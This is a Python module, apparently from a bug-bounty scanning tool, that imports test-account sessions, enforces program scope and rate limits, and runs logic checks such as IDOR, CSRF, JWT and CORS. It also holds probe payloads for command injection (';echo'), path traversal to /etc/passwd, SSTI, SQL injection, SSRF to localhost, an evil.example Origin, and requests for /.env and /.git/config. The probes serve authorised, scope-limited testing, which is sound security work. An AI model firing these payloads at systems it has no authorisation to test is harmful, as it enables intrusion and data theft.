"""Authenticated Bug Bounty mode (0.5.11).

Real bug bounty is NOT "paste URL, pentest done": programs have scope
rules, you log in yourself with test accounts, and the valuable bugs
are logic bugs (IDOR, access control, workflow) that only appear
authenticated. This module implements that workflow:

  1. Scope/program rules import (allowed/excluded domains, rate limit)
  2. Login/session: the USER logs in in their own browser, then imports
     the session (Cookie header paste, HAR file, or Burp raw request).
     Two test accounts A/B with roles. Sessions are Fernet-encrypted at
     rest, never returned, never in reports (evidence is redacted).
  3. Authenticated crawl (pages/APIs/params) inside scope only.
  4. Logic tests: IDOR A-vs-B, role access control, CSRF, session
     cookie flags/fixation/timeout, password-reset & OTP observation
     (GET only), price/quantity hidden-field tamper (confirm-gated),
     workflow skip, mass assignment (confirm-gated, harmless probe
     field), JWT alg/exp, credentialed CORS, GraphQL introspection.
  5. Bug-bounty-style report: title, CVSS, redacted steps, impact, fix.

Safety by construction: scope allowlist enforced before every request,
excluded domains never touched, rate limit honoured, no brute force,
no DoS, no destructive actions, no real-user data (only the user's own
test accounts), state-changing probes only with explicit confirmation.
"""
import base64
import hashlib
import json
import os
import re
import threading
import time
import uuid
from html.parser import HTMLParser
from urllib.parse import parse_qsl, urlencode, urljoin, urlparse

import httpx

from . import config, crypto, lab_gaps3, techniques
from .http_client import sync_client

STORE = config.DATA_DIR / "bugbounty.json"
MAX_PAGES = 40
STATE_CHANGING = ("price-tamper", "mass-assignment")


def _load() -> dict:
    if STORE.exists():
        try:
            return json.loads(STORE.read_text())
        except Exception:
            pass
    return {"programs": {}, "sessions": {}, "scans": {}}


def _save(data: dict) -> None:
    STORE.parent.mkdir(parents=True, exist_ok=True)
    STORE.write_text(json.dumps(data, indent=1))
    try:
        os.chmod(STORE, 0o600)
    except OSError:
        pass


# --------------------------------------------------------------- scope
def _host(url_or_host: str) -> str:
    s = (url_or_host or "").strip().lower()
    if "://" in s:
        return (urlparse(s).hostname or "").lower()
    if "/" in s and re.fullmatch(r"[0-9.]+/\d{1,2}", s):
        return s
    return s.split("/")[0].split(":")[0].lstrip("*.")


def parse_scope(text: str) -> dict:
    """Parse program rules: JSON or free text (HackerOne/Bugcrowd paste).
    Extracts allowed/excluded domains + rate limit; user reviews before save."""
    text = (text or "").strip()
    allowed, excluded, rate = [], [], None
    options = {"exact_hosts": False, "custom_headers": {},
               "excluded_paths": [], "safe_mode": False, "use_env_proxy": False,
               "user_agent": "ITACHI-BugBounty/0.5.17 intigriti"}
    try:
        obj = json.loads(text)
        if isinstance(obj, dict):
            allowed = [_host(x) for x in obj.get("allowed", [])]
            excluded = [_host(x) for x in obj.get("excluded", [])]
            rate = obj.get("rate_limit_rps") or obj.get("rate_limit")
            options["exact_hosts"] = bool(obj.get("exact_hosts"))
            options["safe_mode"] = bool(obj.get("safe_mode"))
            options["use_env_proxy"] = bool(obj.get("use_env_proxy"))
            options["excluded_paths"] = [str(x).lower() for x in obj.get("excluded_paths", [])]
            if isinstance(obj.get("custom_headers"), dict):
                options["custom_headers"] = {str(k): str(v) for k, v in obj["custom_headers"].items()}
            if obj.get("user_agent"):
                options["user_agent"] = str(obj["user_agent"])
    except Exception:
        for line in text.splitlines():
            low = line.lower()
            domains = re.findall(r"(?:\*\.)?([a-z0-9-]+\.[a-z]{2,}(?:\.[a-z]{2,})?|\d{1,3}(?:\.\d{1,3}){3}(?:/\d{1,2})?|\[[0-9a-f:]+\]|localhost)", low)
            domains = [d.strip("[]") for d in domains]
            if any(k in low for k in ("out of scope", "excluded", "not allowed", "do not test")):
                excluded += domains
            elif any(k in low for k in ("in scope", "allowed", "eligible", "scope")):
                allowed += domains
            m = re.search(r"(\d+(?:\.\d+)?)\s*(?:req|request|rps|/s|per second)", low)
            if m:
                rate = float(m.group(1))
    allowed = sorted({d for d in allowed if d and d not in excluded})
    excluded = sorted(set(excluded))
    return {"allowed": allowed, "excluded": excluded,
            "rate_limit_rps": min(float(rate), 5.0) if rate else 2.0,
            **options}


def save_program(name: str, scope_text: str, confirm_authorized: bool) -> dict:
    if not confirm_authorized:
        raise ValueError("Confirm you are authorized by the program rules first.")
    scope = parse_scope(scope_text)
    if not scope["allowed"]:
        raise ValueError("No allowed domains found in scope. Add at least one in-scope domain.")
    data = _load()
    pid = uuid.uuid4().hex[:10]
    data["programs"][pid] = {"id": pid, "name": name or "Bug Bounty Program",
                             **scope, "created_at": int(time.time())}
    _save(data)
    return data["programs"][pid]


def list_programs() -> list:
    return list(_load()["programs"].values())


def in_scope(program: dict, url: str) -> bool:
    host = _host(url)
    if not host:
        return False
    path = (urlparse(url).path or "/").lower() if "://" in (url or "") else "/"
    for blocked in program.get("excluded_paths", []):
        if blocked and blocked in path:
            return False
    for e in program["excluded"]:
        ip_match = lab_gaps3.ip_in_scope_entry(host, e)
        if ip_match or host == e or host.endswith("." + e):
            return False
    for a in program["allowed"]:
        a = a[2:] if a.startswith("*.") else a
        ip_match = lab_gaps3.ip_in_scope_entry(host, a)
        if ip_match is not None:
            if ip_match:
                return True
            continue
        if program.get("exact_hosts"):
            if host == a:
                return True
        elif host == a or host.endswith("." + a):
            return True
    return False


# --------------------------------------------------------------- session import
def parse_cookie_header(text: str) -> dict:
    cookies = {}
    for part in (text or "").split(";"):
        if "=" in part:
            k, v = part.strip().split("=", 1)
            if k:
                cookies[k] = v
    return cookies


def parse_har(text: str) -> dict:
    """Extract cookies + Authorization from the first HAR entry."""
    har = json.loads(text)
    entries = har.get("log", {}).get("entries", [])
    cookies, headers, url = {}, {}, ""
    for e in entries:
        req = e.get("request", {})
        url = url or req.get("url", "")
        for c in req.get("cookies", []):
            cookies[c["name"]] = c["value"]
        for h in req.get("headers", []):
            if h["name"].lower() == "cookie":
                cookies.update(parse_cookie_header(h["value"]))
            if h["name"].lower() == "authorization":
                headers["Authorization"] = h["value"]
        if cookies or headers:
            break
    return {"cookies": cookies, "headers": headers, "url": url}


def parse_burp_request(text: str) -> dict:
    """Parse a raw Burp request (request line + headers)."""
    lines = (text or "").replace("\r\n", "\n").split("\n")
    cookies, headers, host, path = {}, {}, "", "/"
    m = re.match(r"\w+\s+(\S+)\s+HTTP/", lines[0]) if lines else None
    if m:
        path = m.group(1)
    for line in lines[1:]:
        if not line.strip():
            break
        if ":" not in line:
            continue
        k, v = line.split(":", 1)
        k, v = k.strip(), v.strip()
        if k.lower() == "cookie":
            cookies.update(parse_cookie_header(v))
        elif k.lower() == "host":
            host = v
        elif k.lower() == "authorization":
            headers["Authorization"] = v
    url = f"https://{host}{path}" if host else ""
    return {"cookies": cookies, "headers": headers, "url": url}


def import_session(program_id: str, account: str, role: str, kind: str,
                   payload: str, base_url: str = "") -> dict:
    """Store an imported session encrypted. Account is 'A' or 'B'."""
    data = _load()
    if program_id not in data["programs"]:
        raise ValueError("Program not found. Save scope first (Step 1).")
    if account not in ("A", "B"):
        raise ValueError("Account must be A or B (two test accounts).")
    if kind == "cookie":
        parsed = {"cookies": parse_cookie_header(payload), "headers": {}, "url": base_url}
    elif kind == "har":
        parsed = parse_har(payload)
    elif kind == "burp":
        parsed = parse_burp_request(payload)
    else:
        raise ValueError("Import kind must be cookie, har or burp.")
    if not parsed["cookies"] and not parsed["headers"]:
        raise ValueError("No session cookie/token found in the import. "
                         "Log in in your browser first, then copy the Cookie header.")
    sid = f"{program_id}:{account}"
    data["sessions"][sid] = {
        "program_id": program_id, "account": account, "role": role or "user",
        "base_url": base_url or parsed["url"],
        "secret_enc": crypto.encrypt(json.dumps(
            {"cookies": parsed["cookies"], "headers": parsed["headers"]})),
        "cookie_names": sorted(parsed["cookies"].keys()),
        "has_bearer": bool(parsed["headers"].get("Authorization")),
        "imported_at": int(time.time()),
    }
    _save(data)
    s = data["sessions"][sid]
    return {k: s[k] for k in ("account", "role", "base_url", "cookie_names", "has_bearer")}


def session_status(program_id: str) -> list:
    data = _load()
    out = []
    for acc in ("A", "B"):
        s = data["sessions"].get(f"{program_id}:{acc}")
        out.append({"account": acc, "configured": bool(s),
                    "role": s["role"] if s else None,
                    "cookie_names": s["cookie_names"] if s else [],
                    "has_bearer": s["has_bearer"] if s else False,
                    "base_url": s["base_url"] if s else ""})
    return out


def _session_secret(program_id: str, account: str) -> dict:
    s = _load()["sessions"].get(f"{program_id}:{account}")
    if not s:
        return {"cookies": {}, "headers": {}}
    return json.loads(crypto.decrypt(s["secret_enc"]) or "{}")


# --------------------------------------------------------------- redaction / report
def redact(text: str) -> str:
    out = crypto.redact_text(text or "")
    out = re.sub(r"(?i)(cookie\s*:\s*)[^\n]+", r"\1[REDACTED]", out)
    out = re.sub(r"(?i)(set-cookie\s*:\s*[^=]+=)[^;\n]+", r"\1[REDACTED]", out)
    return out


def _finding(check, title, severity, cvss, url, evidence, impact, fix, status="CONFIRMED"):
    return {"check_id": check, "title": title, "severity": severity,
            "cvss": cvss, "affected": url, "status": status,
            "evidence": redact(evidence)[:1200], "impact": impact, "fix": fix,
            "fingerprint": hashlib.sha256(f"{check}|{url}".encode()).hexdigest()[:16]}


def bounty_report(scan: dict) -> str:
    sev = {}
    for f in scan["findings"]:
        sev[f["severity"]] = sev.get(f["severity"], 0) + 1
    summary = ", ".join(f"{k}: {sev[k]}" for k in
                        ("CRITICAL", "HIGH", "MEDIUM", "LOW") if sev.get(k)) \
        or "none"
    lines = [f"# Bug Bounty Report — {scan['program_name']}",
             f"Target: {scan['base_url']}  ·  Accounts: A/B test accounts  ·  "
             f"Pages crawled: {scan['pages_crawled']}  ·  "
             f"Requests: {scan.get('requests', '?')}",
             f"**Findings:** {len(scan['findings'])} ({summary})  ·  "
             f"**Flags captured:** {', '.join(scan.get('flags', [])) or 'none'}",
             "", "**Methodology:** authenticated crawl as A, replay as B + "
             "anonymous, logic/access-control checks, safe marker probes, "
             "all inside program scope at program rate limit. No brute "
             "force, DoS, destructive or real-user-data access.", ""]
    if not scan["findings"]:
        lines.append("No confirmed logic findings in this run. "
                     "Coverage notes below — absence here is not proof of safety.")
    for i, f in enumerate(scan["findings"], 1):
        lines += [f"## {i}. {f['title']}", "",
                  f"- **Severity:** {f['severity']} (CVSS {f['cvss']})",
                  f"- **Affected:** {f['affected']}",
                  f"- **Status:** {f['status']}", "",
                  "**Steps to reproduce (redacted):**", "```", f["evidence"], "```", "",
                  f"**Impact:** {f['impact']}", "",
                  f"**Recommended fix:** {f['fix']}", "",
                  (lambda t: f"**Technique:** {t['name']} ({t['source']}) — evidence to keep: {t['evidence']}" if t else "**Technique:** general logic test")(techniques.technique_for_check(f.get("check_id",""))), ""]
    lines += ["## Techniques used (ranked by learning memory)", ""]
    for t in techniques.recommend(scan.get("base_url",""), limit=5):
        lines.append(f"- {t['name']} (learned score {t['score']}) — {t['source']}")
    lines += ["", "## Coverage / not tested", ""]
    lines += [f"- {n}" for n in scan.get("notes", [])]
    lines += ["", "_Sessions/cookies are never included in this report._"]
    return redact("\n".join(lines))


# --------------------------------------------------------------- crawl + logic tests
class _Links(HTMLParser):
    def __init__(self):
        super().__init__()
        self.links, self.forms = [], []
        self._form = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "a" and a.get("href"):
            self.links.append(a["href"])
        if tag == "form":
            self._form = {"action": a.get("action", ""), "method": a.get("method", "get").lower(),
                          "inputs": []}
        if tag == "input" and self._form is not None:
            self._form["inputs"].append(a)

    def handle_endtag(self, tag):
        if tag == "form" and self._form is not None:
            self.forms.append(self._form)
            self._form = None


class _RateLimiter:
    """One limiter shared by A/B/anon clients: program rate is global,
    not per-client (3 clients x 2rps would break a 2rps program rule)."""
    def __init__(self, rate):
        self.rate, self.last, self.lock = max(float(rate), 0.2), 0.0, threading.Lock()
    def wait(self):
        with self.lock:
            now = time.time()
            start = max(now, self.last + 1.0 / self.rate)
            self.last = start
        delay = start - now
        if delay > 0:
            time.sleep(delay)
    def halve(self):
        with self.lock:
            self.rate = max(self.rate / 2, 0.2)


class _Client:
    def __init__(self, program, secret, rate, limiter=None):
        self.program, self.rate, self.last = program, max(rate, 0.2), 0.0
        self.limiter = limiter or _RateLimiter(rate)
        # pentest traffic goes direct: env proxies break IP-only/VPN
        # targets and would leak scope traffic to a third party
        self.http = sync_client(timeout=15, follow_redirects=False,
                                 trust_env=bool(program.get("use_env_proxy")),
                                 cookies=secret.get("cookies", {}),
                                 headers={"User-Agent": program.get(
                                              "user_agent", "ITACHI-BugBounty/0.5.17 intigriti"),
                                          **secret.get("headers", {}),
                                          # program-required headers always win
                                          **program.get("custom_headers", {})})
        self.requests = 0

    def request(self, method, url, **kw):
        if not in_scope(self.program, url):
            return None  # scope enforced before every request
        self.limiter.wait()
        self.last = time.time()
        resp = None
        for attempt in range(4):
            self.requests += 1
            try:
                resp = self.http.request(method, url, **kw)
            except httpx.HTTPError:
                resp = None
            retryable = method.upper() in ("GET", "HEAD", "OPTIONS") and attempt < 3
            if retryable and (resp is None or resp.status_code in (502, 503, 504)):
                # reverse-proxy / upstream blip: honour Retry-After (capped),
                # session cookies in the jar persist across retries
                wait_s = lab_gaps3.parse_retry_after(
                    resp.headers.get("retry-after") if resp is not None else None,
                    default=0.3 * (attempt + 1))
                self.retries = getattr(self, "retries", 0) + 1
                time.sleep(wait_s)
                self.limiter.wait()
                continue
            break
        if resp is None:
            return None
        if resp.status_code == 429:  # respect program rate limit, back off once
            retry = resp.headers.get("retry-after", "")
            wait_s = min(float(retry), 30) if retry.replace(".", "").isdigit() else 2.0
            time.sleep(wait_s)
            self.rate = max(self.rate / 2, 0.2)  # halve rate for rest of scan
            self.limiter.halve()
            self.limiter.wait()
            self.requests += 1
            try:
                return self.http.request(method, url, **kw)
            except httpx.HTTPError:
                return resp
        return resp

    def get(self, url, follow_in_scope=False, **kw):
        resp = self.request("GET", url, **kw)
        hops = 0
        while follow_in_scope and resp is not None and \
                resp.status_code in (301, 302, 303, 307, 308) and hops < 3:
            nxt = urljoin(url, resp.headers.get("location", ""))
            if not in_scope(self.program, nxt):
                break  # never follow to third-party/out-of-scope
            url, hops = nxt, hops + 1
            resp = self.request("GET", url, **kw)
        return resp


def _is_login(resp) -> bool:
    if resp is None:
        return False
    if resp.status_code in (401, 403):
        return True
    loc = resp.headers.get("location", "").lower()
    if resp.status_code in (301, 302, 303) and "login" in loc:
        return True
    # after following an in-scope redirect, landing on a login page
    # means the imported session is expired, even though status is 200
    try:
        return "login" in resp.url.path.lower()
    except Exception:
        return False


def _jwt_findings(secret, base):
    out = []
    tokens = list(secret.get("cookies", {}).values()) + \
        [secret.get("headers", {}).get("Authorization", "")]
    for tok in tokens:
        tok = tok.replace("Bearer ", "").strip()
        parts = tok.split(".")
        if len(parts) != 3:
            continue
        try:
            pad = "=" * (-len(parts[0]) % 4)
            header = json.loads(base64.urlsafe_b64decode(parts[0] + pad))
            pad = "=" * (-len(parts[1]) % 4)
            payload = json.loads(base64.urlsafe_b64decode(parts[1] + pad))
        except Exception:
            continue
        if str(header.get("alg", "")).lower() == "none":
            out.append(_finding("jwt-alg-none", "JWT accepts alg=none", "CRITICAL", 9.1,
                                base, "JWT header alg=none in session token",
                                "Anyone can forge a session for any user.",
                                "Reject alg=none; pin the expected algorithm server-side."))
        exp, iat = payload.get("exp"), payload.get("iat")
        if exp and iat and exp - iat > 30 * 86400:
            out.append(_finding("jwt-long-exp", "JWT session lifetime over 30 days",
                                "MEDIUM", 5.3, base,
                                f"JWT exp-iat = {(exp-iat)//86400} days",
                                "A stolen token stays valid for a long time.",
                                "Shorten access-token lifetime; use rotating refresh tokens."))
        if not exp:
            out.append(_finding("jwt-no-exp", "JWT has no expiry", "HIGH", 7.5, base,
                                "JWT payload has no exp claim",
                                "Stolen token never expires.",
                                "Add exp and server-side revocation."))
    return out


def run_scan(program_id: str, base_url: str, confirm_state_changing: bool = False,
             max_pages: int = MAX_PAGES) -> dict:
    data = _load()
    program = data["programs"].get(program_id)
    if not program:
        raise ValueError("Program not found. Save scope first (Step 1).")
    if not in_scope(program, base_url):
        raise ValueError(f"{_host(base_url)} is not in scope for this program. "
                         "Add it in Step 1 only if the program rules allow it.")
    status = {s["account"]: s for s in session_status(program_id)}
    if not status["A"]["configured"]:
        raise ValueError("No session for account A. Log in in your browser and "
                         "import the session first (Step 2).")
    rate = program["rate_limit_rps"]
    safe = bool(program.get("safe_mode"))
    limiter = _RateLimiter(rate)
    sec_a, sec_b = _session_secret(program_id, "A"), _session_secret(program_id, "B")
    a = _Client(program, sec_a, rate, limiter)
    b = _Client(program, sec_b, rate, limiter) if status["B"]["configured"] else None
    anon = _Client(program, {"cookies": {}, "headers": {}}, rate, limiter)
    if safe:
        notes_safe = ("Safe program mode: exact-host scope, shared global rate "
                      "limiter, required program headers on every request, "
                      "no port scan / directory brute / login attempts / "
                      "metadata SSRF / timing probes.")
    findings, notes = [], []
    if safe:
        notes.append(notes_safe)
    if not b:
        notes.append("Account B not configured — IDOR/role comparison skipped. "
                     "Add a second test account for logic testing.")

    # session validity / expiry
    home = a.get(base_url, follow_in_scope=True)
    if home is None:
        raise ValueError("Could not reach target in scope.")
    if _is_login(home):
        raise ValueError("Session A looks expired (login redirect/401). "
                         "Log in again in your browser and re-import the session.")
    for name, value in sec_a.get("cookies", {}).items():
        if re.search(r"sess|auth|token", name, re.I):
            notes.append(f"Session cookie '{name}' imported (value never shown).")

    # authenticated crawl (A)
    seen, queue, pages = set(), [base_url], {}
    forms_all = []
    while queue and len(seen) < max_pages:
        url = queue.pop(0).split("#")[0]
        if url in seen or not in_scope(program, url):
            continue
        seen.add(url)
        resp = a.get(url)
        if resp is None or resp.status_code >= 400:
            continue
        if resp.status_code in (301, 302, 303, 307, 308):
            # record redirect page itself (open-redirect checks need it),
            # queue the in-scope target, never follow out of scope
            pages[url] = {"status": resp.status_code, "body": resp.text[:200000],
                          "headers": dict(resp.headers)}
            nxt = urljoin(url, resp.headers.get("location", ""))
            if in_scope(program, nxt) and nxt not in seen:
                queue.append(nxt)
            continue
        body = resp.text[:200000]
        pages[url] = {"status": resp.status_code, "body": body,
                      "headers": dict(resp.headers)}
        if "text/html" in resp.headers.get("content-type", ""):
            p = _Links()
            try:
                p.feed(body)
            except Exception:
                pass
            for href in p.links:
                nxt = urljoin(url, href)
                if in_scope(program, nxt) and nxt not in seen:
                    queue.append(nxt)
            for f in p.forms:
                f["page"] = url
                forms_all.append(f)
    notes.append(f"Crawled {len(pages)} authenticated pages/APIs as account A.")

    # IDOR: numeric-id URLs owned by A, replay as B and anonymous
    id_urls = [u for u in pages if re.search(r"/\d+(?:[/?#]|$)", u) or
               re.search(r"[?&](id|user_id|order_id|account_id)=\d+", u)]
    for url in id_urls[:15]:
        if b:
            rb = b.get(url)
            if rb is not None and rb.status_code == 200 and not _is_login(rb) and \
                    len(rb.text) > 20 and rb.text[:200] == pages[url]["body"][:200]:
                findings.append(_finding(
                    "idor", f"IDOR: account B can read account A's object at {urlparse(url).path}",
                    "HIGH", 7.5, url,
                    f"GET {url} as B -> 200, same object body as A (cookies redacted)",
                    "Any logged-in user can read other users' objects by changing the id.",
                    "Check object ownership on every request (object-level authorization)."))
        ra = anon.get(url)
        if ra is not None and ra.status_code == 200 and len(ra.text) > 20 and \
                ra.text[:200] == pages[url]["body"][:200]:
            findings.append(_finding(
                "authz-missing", f"Authenticated object readable without login: {urlparse(url).path}",
                "HIGH", 7.5, url, f"GET {url} without session -> 200 with object body",
                "Private object data is exposed to anyone.",
                "Require authentication + ownership check."))

    # role access control: admin-looking pages reachable by A (user role)
    role_a = (status["A"]["role"] or "user").lower()
    if role_a not in ("admin", "administrator"):
        for url in pages:
            if re.search(r"/admin|/manage|/internal", urlparse(url).path, re.I):
                findings.append(_finding(
                    "role-access", f"Non-admin account A ({role_a}) can open {urlparse(url).path}",
                    "HIGH", 8.1, url, f"GET {url} as A role={role_a} -> 200",
                    "Privilege escalation / broken access control.",
                    "Enforce role checks server-side on every admin route."))

    # CSRF: POST forms without token
    for f in forms_all:
        if f["method"] == "post":
            names = [i.get("name", "").lower() for i in f["inputs"]]
            if not any("csrf" in n or "token" in n for n in names):
                findings.append(_finding(
                    "csrf", f"State-changing form without CSRF token on {urlparse(f['page']).path}",
                    "MEDIUM", 6.5, f["page"],
                    f"POST form action={f['action'] or f['page']} inputs={names} (no csrf token)",
                    "Attacker site can submit this form as the victim.",
                    "Per-session anti-CSRF token + SameSite=Lax/Strict cookies."))
            # price/quantity hidden fields
            hidden = {i.get("name", ""): i.get("value", "") for i in f["inputs"]
                      if i.get("type") == "hidden" and
                      re.search(r"price|amount|total|quantity|qty", i.get("name", ""), re.I)}
            if hidden:
                if confirm_state_changing:
                    notes.append(f"Price-field form on {f['page']} present; tamper probe "
                                 "needs a sandbox cart — recorded for manual verify, "
                                 "no order placed.")
                findings.append(_finding(
                    "price-tamper-surface", "Price/quantity sent from client in hidden field",
                    "MEDIUM", 5.3, f["page"],
                    f"hidden fields {list(hidden)} on POST form (values redacted in report)",
                    "If server trusts client price, orders can be underpaid.",
                    "Recompute price/quantity server-side from product id.",
                    status="LIKELY"))

    # workflow skip: success/checkout pages direct
    for url in list(pages):
        if re.search(r"success|thank|complete|checkout/confirm", url, re.I):
            r = anon.get(url)
            if r is not None and r.status_code == 200:
                notes.append(f"Workflow page {url} reachable directly — verify "
                             "server-side state machine manually.")

    # password reset / OTP observation (GET only, never submit)
    for url in pages:
        if re.search(r"forgot|reset|otp|verify", url, re.I):
            notes.append(f"Auth flow page observed (GET only): {url}. Check reset-token "
                         "expiry/single-use and OTP rate limiting manually with your "
                         "own test account — ITACHI does not brute force.")

    # CORS credentialed
    r = a.request("GET", base_url, headers={"Origin": "https://evil.example"})
    if r is not None:
        acao = r.headers.get("access-control-allow-origin", "")
        acac = r.headers.get("access-control-allow-credentials", "")
        if acao == "https://evil.example" and acac.lower() == "true":
            findings.append(_finding(
                "cors-credentialed", "CORS reflects any origin with credentials",
                "HIGH", 7.5, base_url,
                "Origin https://evil.example reflected + Allow-Credentials: true",
                "Any website can read authenticated responses as the victim.",
                "Allowlist trusted origins; never reflect with credentials."))

    # GraphQL introspection (read-only query)
    for gql in ("/graphql", "/api/graphql"):
        url = urljoin(base_url, gql)
        if not in_scope(program, url):
            continue
        r = anon.request("POST", url, json={"query": "{__schema{queryType{name}}}"})
        if r is not None and r.status_code == 200 and "__schema" in r.text:
            findings.append(_finding(
                "graphql-introspection", "GraphQL introspection enabled without auth",
                "MEDIUM", 5.3, url, "POST {__schema{queryType{name}}} -> schema returned",
                "Full API schema exposed, easing targeted attacks.",
                "Disable introspection in production; require auth."))
            break

    findings += _jwt_findings(sec_a, base_url)
    if not confirm_state_changing:
        notes.append("State-changing probes (price tamper submit, mass assignment) "
                     "were NOT run — tick confirmation to allow them on your own "
                     "test account/sandbox only.")
    else:
        # mass assignment: harmless probe field on profile-like endpoint
        for url in pages:
            if re.search(r"profile|account|settings|/me\b", url, re.I):
                r = a.request("PATCH", url, json={"itachi_probe_field": "itachi"})
                if r is not None and r.status_code in (200, 201) and \
                        "itachi_probe_field" in r.text:
                    findings.append(_finding(
                        "mass-assignment", "Mass assignment: unknown field accepted on profile update",
                        "MEDIUM", 6.5, url,
                        "PATCH with extra field itachi_probe_field was reflected/stored",
                        "Attackers may set privileged fields (role/is_admin) the same way.",
                        "Allowlist bindable fields server-side (DTO)."))
                break


    # ---- active safe probes on crawled params/forms (in-scope, rate-limited)
    marker = "itachiXSSprobe123"
    for url in list(pages)[:20]:
        parsed = urlparse(url)
        qs = dict(parse_qsl(parsed.query))
        for param in list(qs)[:4]:
            for payload, check, title, sev, cvss in [
                ("'", "sqli", "SQL injection (error-based)", "HIGH", 8.6),
                (marker, "xss", "Reflected XSS (unencoded marker)", "HIGH", 7.2)]:
                test_qs = dict(qs); test_qs[param] = qs[param] + payload if check=="sqli" else marker
                turl = parsed._replace(query=urlencode(test_qs)).geturl()
                r = a.get(turl)
                if r is None: continue
                if check == "sqli" and re.search(r"sql syntax|mysql|sqlite|postgres|ora-\d|unclosed quotation", r.text, re.I):
                    findings.append(_finding("sqli", f"{title} in parameter {param}",
                        sev, cvss, url, f"GET {turl} -> SQL error in response",
                        "Database can be read/modified via injection.",
                        "Parameterized queries everywhere."))
                if check == "xss" and marker in r.text and "text/html" in r.headers.get("content-type",""):
                    findings.append(_finding("xss", f"{title} in parameter {param}",
                        sev, cvss, url, f"GET {turl} -> marker reflected unencoded in HTML",
                        "Script execution in victim browser.",
                        "Context-encode output; strict CSP."))
            if not safe and re.search(r"url|uri|fetch|redirect|callback|image", param, re.I):
                test_qs = dict(qs); test_qs[param] = "http://127.0.0.1:9/itachi-ssrf-probe"
                turl = parsed._replace(query=urlencode(test_qs)).geturl()
                r = a.get(turl)
                if r is not None and "itachi-ssrf-probe" in r.text and r.status_code == 200:
                    findings.append(_finding("ssrf", f"SSRF surface in parameter {param}",
                        "HIGH", 8.6, url, f"GET {turl} -> server fetched internal URL marker",
                        "Internal services/metadata reachable.",
                        "Allowlist fetch destinations; block private IPs.",
                        status="LIKELY"))
    # file upload forms
    for f in forms_all:
        for i in f["inputs"]:
            if i.get("type") == "file":
                accept = i.get("accept", "")
                if not accept:
                    findings.append(_finding("file-upload",
                        "File upload form without accept restriction",
                        "MEDIUM", 5.3, f["page"],
                        f"upload input {i.get('name')} on {f['page']} has no accept attribute",
                        "Executable/oversized uploads may be accepted if server checks are weak.",
                        "Server-side extension+MIME allowlist, size cap, store outside webroot.",
                        status="LIKELY"))
    # price tamper submit (confirm-gated, own test account only)
    if confirm_state_changing:
        for f in forms_all:
            hidden = {i.get("name",""): i.get("value","") for i in f["inputs"] if i.get("name")}
            price_keys = [k for k in hidden if re.search(r"price|amount|total", k, re.I)]
            if f["method"] == "post" and price_keys:
                data_form = dict(hidden)
                for k in price_keys: data_form[k] = "1"
                action = urljoin(f["page"], f["action"] or f["page"])
                if in_scope(program, action):
                    r = a.request("POST", action, data=data_form)
                    if r is not None and r.status_code in (200,201) and re.search(r"total[^0-9]{0,20}1\b|price[^0-9]{0,20}1\b", r.text, re.I):
                        findings.append(_finding("price-tamper",
                            "Price tampering accepted by server", "HIGH", 7.5, action,
                            "POST with tampered price=1 accepted, total reflected as 1",
                            "Orders can be placed below real price.",
                            "Recompute price server-side from product id."))
                break

    # ---- 0.5.12 lab-learned probes: dir discovery, cmd-inj, LFI, SSTI
    attempted = ["idor","authz-missing","role-access","csrf","cors-credentialed",
                 "graphql-introspection","jwt-alg-none","sqli","xss","ssrf",
                 "file-upload","price-tamper","mass-assignment"]
    # directory discovery: curated paths vs soft-404 baseline
    attempted.append("dir-discovery")
    if safe:
        notes.append("Directory discovery skipped in safe program mode.")
    base_resp = a.get(urljoin(base_url, "/itachi-nonexistent-baseline-404"))
    baseline_len = len(base_resp.text) if base_resp is not None else -1
    for path in (() if safe else ("/admin","/backup","/dev","/development","/.git/config",
                 "/api/docs","/swagger","/robots.txt","/.env","/config")):
        url = urljoin(base_url, path)
        if url in pages or not in_scope(program, url):
            continue
        r = a.get(url)
        if r is not None and r.status_code == 200 and len(r.text) > 10 and \
                abs(len(r.text) - baseline_len) > 20:
            sensitive = path in ("/.git/config", "/.env", "/backup", "/config")
            findings.append(_finding(
                "exposed-file" if sensitive else "dir-discovery",
                f"{'Sensitive file' if sensitive else 'Hidden path'} exposed: {path}",
                "HIGH" if sensitive else "MEDIUM", 7.5 if sensitive else 5.3, url,
                f"GET {path} -> 200 ({len(r.text)} bytes, differs from 404 baseline)",
                "Hidden/sensitive content reachable without intended access.",
                "Remove from webroot or require authentication; disable directory listing.",
                status="CONFIRMED" if sensitive else "LIKELY"))
    # command injection / LFI / SSTI on crawled params (harmless markers)
    attempted += ["command-injection", "lfi", "ssti"]
    for url in list(pages)[:20]:
        parsed = urlparse(url)
        qs = dict(parse_qsl(parsed.query))
        for param in list(qs)[:4]:
            for payload, check, title, needle in [
                (";echo itachiCMDi123", "command-injection",
                 "OS command injection", "itachiCMDi123"),
                ("../../../../etc/passwd", "lfi",
                 "Path traversal / LFI", "root:"),
                ("{{7*7}}", "ssti", "Server-side template injection", "49")]:
                if check == "ssti" and "49" in pages[url]["body"]:
                    continue  # avoid false positive when 49 already present
                tq = dict(qs); tq[param] = payload
                turl = parsed._replace(query=urlencode(tq)).geturl()
                r = a.get(turl)
                if r is not None and needle in r.text and \
                        needle not in pages[url]["body"]:
                    findings.append(_finding(
                        check, f"{title} in parameter {param}", "CRITICAL"
                        if check == "command-injection" else "HIGH",
                        9.8 if check == "command-injection" else 8.6, url,
                        f"GET {turl} -> marker {needle!r} in response",
                        "Attacker-controlled input reaches shell/filesystem/template engine.",
                        "Avoid shell; allowlist file ids; sandbox templates; validate input."))
    # service enumeration (banner only, in-scope host, common ports)
    attempted.append("open-service")
    if safe:
        notes.append("Port/service enumeration skipped in safe program mode.")
    try:
        if safe:
            raise RuntimeError("safe-mode skip")
        import socket as _sock
        host = _host(base_url)
        for port, svc in [(21,"ftp"),(22,"ssh"),(23,"telnet"),(445,"smb"),
                          (3306,"mysql"),(6379,"redis"),(27017,"mongodb")]:
            try:
                with _sock.create_connection((host, port), timeout=1.5) as sk:
                    sk.settimeout(1.5)
                    try: banner = sk.recv(128).decode(errors="ignore").strip()[:80]
                    except Exception: banner = ""
                notes.append(f"Open service {svc} on {host}:{port} banner={banner!r} "
                             "(banner only, no credential testing).")
                if svc in ("telnet", "redis", "mongodb"):
                    findings.append(_finding(
                        "weak-service", f"Risky service exposed: {svc} on {host}:{port}",
                        "MEDIUM", 5.3, base_url,
                        f"TCP connect {host}:{port} banner={banner!r}",
                        "Legacy/unauthenticated-by-default services are common entry points.",
                        "Close or firewall; require auth; prefer SSH/SFTP.", status="LIKELY"))
            except OSError:
                pass
    except Exception:
        pass
    # ---- 0.5.13 hardening probes: headers, cookie flags, open redirect,
